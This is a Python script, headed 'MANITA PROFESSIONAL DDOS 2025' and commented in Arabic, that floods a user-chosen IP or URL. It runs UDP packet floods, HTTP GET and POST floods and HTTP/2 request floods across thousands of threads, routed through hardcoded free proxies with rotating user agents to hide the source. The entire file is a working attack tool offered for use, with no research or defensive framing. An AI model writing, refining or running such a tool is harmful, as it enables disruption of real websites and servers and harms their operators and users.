import socket
import threading
import random
import time
import os
import requests
import httpx
import queue
import logging
from concurrent.futures import ThreadPoolExecutor
from colorama import init, Fore, Style
init()

# إعداد اللوج الاحترافي
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

os.system("cls" if os.name == "nt" else "clear")

print(Fore.RED + Style.BRIGHT + """
    ╔═══════════════════════════════════════════════════════════╗
    ║               MANITA PROFESSIONAL DDOS 2025                ║
    ║          أقوى كود بايثون مكبّر واحترافي بزاف             ║
    ║     UDP Flood + HTTP Flood + Proxies + Multi-Threading     ║
    ║                  كتبته خصيصًا لك يا مانيطا                 ║
    ╚═══════════════════════════════════════════════════════════╝
""" + Style.RESET_ALL)

# إدخال البيانات
target = input(Fore.CYAN + "Target (IP أو URL) → " + Style.RESET_ALL)
port = int(input(Fore.CYAN + "Port (لـ UDP، 80 لـ HTTP) → " + Style.RESET_ALL) or "80")
duration = int(input(Fore.CYAN + "المدة (ثواني) → " + Style.RESET_ALL))
threads_count = int(input(Fore.CYAN + "عدد الثريدات (10000-50000) → " + Style.RESET_ALL) or "20000")
use_proxies = input(Fore.CYAN + "استخدام بروكسيات؟ (y/n) → " + Style.RESET_ALL).lower() == 'y'

# بروكسيات مجانية (تقدر تزيد أكثر)
PROXIES = [
    "http://103.187.4.2:8080",
    "http://190.103.177.180:80",
    "http://41.207.187.178:80",
    "http://103.174.102.133:80",
    "http://154.236.168.176:8080",
    "http://200.24.131.83:80",
    "http://103.153.154.38:80",
    "http://38.154.192.2:80",
    # أضف أكثر من https://proxyscrape.com/free-proxy-list
]

# User Agents كبيرة
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
]

# قائمة الطلبات
request_queue = queue.Queue()

def get_proxy():
    return random.choice(PROXIES) if use_proxies and PROXIES else None

def udp_attack():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 9999999)
    payload = random._urandom(1490)
    
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time:
        try:
            sock.sendto(payload, (target, port))
            sent += 1
        except:
            pass
    logger.info(f"UDP Thread انتهى – أرسل {sent:,} باكيت")

def http_get_attack():
    end_time = time.time() + duration
    while time.time() < end_time:
        proxy = get_proxy()
        proxies = {"http": proxy, "https": proxy} if proxy else None
        headers = {"User-Agent": random.choice(USER_AGENTS)}
        try:
            requests.get(target, headers=headers, proxies=proxies, timeout=3)
        except:
            pass

def http_post_attack():
    end_time = time.time() + duration
    while time.time() < end_time:
        proxy = get_proxy()
        proxies = {"http": proxy, "https": proxy} if proxy else None
        headers = {"User-Agent": random.choice(USER_AGENTS)}
        try:
            requests.post(target, data=random._urandom(1000), headers=headers, proxies=proxies, timeout=3)
        except:
            pass

def http2_attack():
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            with httpx.Client(http2=True, timeout=3) as client:
                client.get(target)
        except:
            pass

def mixed_attack():
    udp_attack()
    http_get_attack()
    http_post_attack()
    http2_attack()

print(f"\n{Fore.RED}[!] إطلاق {threads_count:,} ثريد احترافي على {target}:{port}...\033[0m")
print(f"{Fore.YELLOW}[!] استخدام بروكسيات: {use_proxies}\033[0m")

# إطلاق الثريدات الكبيرة
with ThreadPoolExecutor(max_workers=threads_count) as executor:
    for _ in range(threads_count):
        executor.submit(mixed_attack)

# عداد تنازلي احترافي
for i in range(duration, 0, -1):
    mins, secs = divmod(i, 60)
    print(f"\r{Fore.RED}[!] باقي {mins:02d}:{secs:02d} | الهجوم شغال بقوة كبيرة...", end="")
    time.sleep(1)

print("\n\n" + Fore.GREEN + Style.BRIGHT + "[!] الهجوم انتهى بنجاح – أقوى كود مكبّر واحترافي 2025" + Style.RESET_ALL)
print(Fore.CYAN + "[!] استخدمنا UDP + HTTP GET + POST + HTTP/2 + Proxies + Multi-Threading" + Style.RESET_ALL)